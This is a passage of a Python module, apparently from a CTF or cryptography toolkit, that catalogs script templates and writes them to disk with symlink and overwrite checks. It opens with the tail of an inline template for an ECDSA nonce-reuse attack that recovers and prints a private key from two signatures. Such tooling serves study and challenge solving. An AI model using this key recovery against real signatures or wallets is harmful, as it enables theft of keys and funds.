    parser.add_argument("-s1", type=lambda x: int(x, 0), required=True, help="s1 value (first signature)")
    parser.add_argument("-s2", type=lambda x: int(x, 0), required=True, help="s2 value (second signature)")
    parser.add_argument("-z1", type=lambda x: int(x, 0), required=True, help="z1 value (hash of first message)")
    parser.add_argument("-z2", type=lambda x: int(x, 0), required=True, help="z2 value (hash of second message)")
    parser.add_argument("-n", type=lambda x: int(x, 0), required=True, help="Curve order (for secp256k1: 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141)")
    args = parser.parse_args()
    
    print("[*] Attempting ECDSA nonce reuse attack...")
    
    try:
        private_key, k = recover_key(args.r, args.s1, args.s2, args.z1, args.z2, args.n)
        
        print(f"[+] Recovered private key: {hex(private_key)}")
        print(f"[+] Nonce (k): {hex(k)}")
        
    except Exception as e:
        print(f"[-] Attack failed: {e}")
        print("[-] Make sure the same nonce was used for both signatures!")

if __name__ == '__main__':
    main()
'''
        }
    },
}


class _LazyScriptEntry(Mapping):
    """Read-only mapping view for a packaged benign script template."""

    def __init__(self, spec: TemplateSpec) -> None:
        self._spec = spec

    def __getitem__(self, key: str) -> str:
        if key == "description":
            return self._spec.description
        if key == "content":
            return load_benign_script_template(self._spec.name)
        raise KeyError(key)

    def __iter__(self) -> Iterator[str]:
        yield "description"
        yield "content"

    def __contains__(self, key: object) -> bool:
        return key in ("description", "content")

    def __len__(self) -> int:
        return 2


class _ScriptCategoryProxy(Mapping):
    """Read-only category mapping preserving exact script ordering."""

    def __init__(self, category: str) -> None:
        self._category = category
        self._entries: Dict[str, object] = {}
        if category in _LEGACY_SCRIPTS:
            for name, info in _LEGACY_SCRIPTS[category].items():
                self._entries[name] = info
        for spec in BENIGN_SCRIPT_TEMPLATES.values():
            if spec.category == category:
                self._entries[spec.name] = _LazyScriptEntry(spec)

    def __getitem__(self, key: str) -> object:
        return self._entries[key]

    def __iter__(self) -> Iterator[str]:
        return iter(self._entries)

    def __len__(self) -> int:
        return len(self._entries)


class _ScriptCatalogProxy(Mapping):
    """Read-only SCRIPTS compatibility view without import-time resource I/O."""

    def __init__(self) -> None:
        self._categories: Dict[str, Mapping] = {
            cat: _ScriptCategoryProxy(cat) for cat in SCRIPT_CATEGORY_ORDER
        }

    def __getitem__(self, key: str) -> Mapping:
        return self._categories[key]

    def __iter__(self) -> Iterator[str]:
        return iter(self._categories)

    def __len__(self) -> int:
        return len(self._categories)


SCRIPTS: Mapping[str, Mapping] = _ScriptCatalogProxy()


def resolve_script_template(script_name: str) -> str:
    """
    Resolve script template text by name without executing or writing files.

    Prefers packaged benign templates and falls back to legacy inline entries.
    """
    if get_benign_script_spec(script_name) is not None:
        return load_benign_script_template(script_name)

    for scripts in _LEGACY_SCRIPTS.values():
        if script_name in scripts:
            return scripts[script_name]["content"]

    raise ValueError(f"Script '{script_name}' not found.")


def publish_template_file(
    content: str,
    dest_path: Path,
    *,
    force: bool = False,
    mode: int = 0o755,
) -> Path:
    """
    Safely publish template text to ``dest_path``.

    Enforces parent directory validation, symlink/non-regular target rejection,
    explicit overwrite control, and atomic replacement on ``force=True``.
    """
    dest_path = Path(dest_path)
    dest_dir = dest_path.parent

    if os.path.lexists(dest_dir):
        st_dir = os.lstat(dest_dir)
        if stat.S_ISLNK(st_dir.st_mode) or not stat.S_ISDIR(st_dir.st_mode):
            raise ValueError(f"Refusing unsafe non-directory destination: {dest_dir}")
    else:
        dest_dir.mkdir(parents=True, exist_ok=True)

    if os.path.lexists(dest_path):
        st = os.lstat(dest_path)
        if stat.S_ISLNK(st.st_mode):
            raise ValueError(f"Refusing to overwrite symlink target: {dest_path}")
        if not stat.S_ISREG(st.st_mode):
            raise ValueError(f"Refusing to overwrite non-regular file: {dest_path}")
        if not force:
            raise FileExistsError(
                f"Refusing to overwrite existing file '{dest_path}'. Pass force=True / --force to overwrite."
            )
        write_text_file_atomic(dest_path, content, mode=mode, preserve_existing_mode=False)
    else:
        if not write_text_file_exclusive(dest_path, content, mode=mode, preserve_existing_mode=False):
            raise FileExistsError(
                f"Refusing to overwrite existing file '{dest_path}'. Pass force=True / --force to overwrite."
            )

    if not hasattr(os, "fchmod"):
        try:
            dest_path.chmod(mode)
        except Exception as e:
            logger.warning(f"Could not make script executable: {e}")

    return dest_path


def generate_script(script_name: str, dest_dir: Path, *, force: bool = False) -> Path:
    """
    Generate a script by name in the target directory.

    Args:
        script_name: The name of the script to generate (e.g. 'rsa_basic').
        dest_dir: The directory where the script will be saved.
        force: Overwrite an existing regular file when True.

    Returns:
        Path to the generated script file.

    Raises:
        ValueError: If the script name is not found or target is a symlink/non-regular file.
        FileExistsError: If the target file exists and force is False.
    """
    script_content = resolve_script_template(script_name)
    file_path = Path(dest_dir) / f"{script_name}.py"
    return publish_template_file(script_content, file_path, force=force, mode=0o755)


def get_available_scripts() -> dict:
    """
    Return a categorized dictionary of available scripts and their descriptions.
    Format: {"Category": {"script_name": "description"}}
    """
    result = {}
    for category, scripts in SCRIPTS.items():
        result[category] = {name: info["description"] for name, info in scripts.items()}
    return result
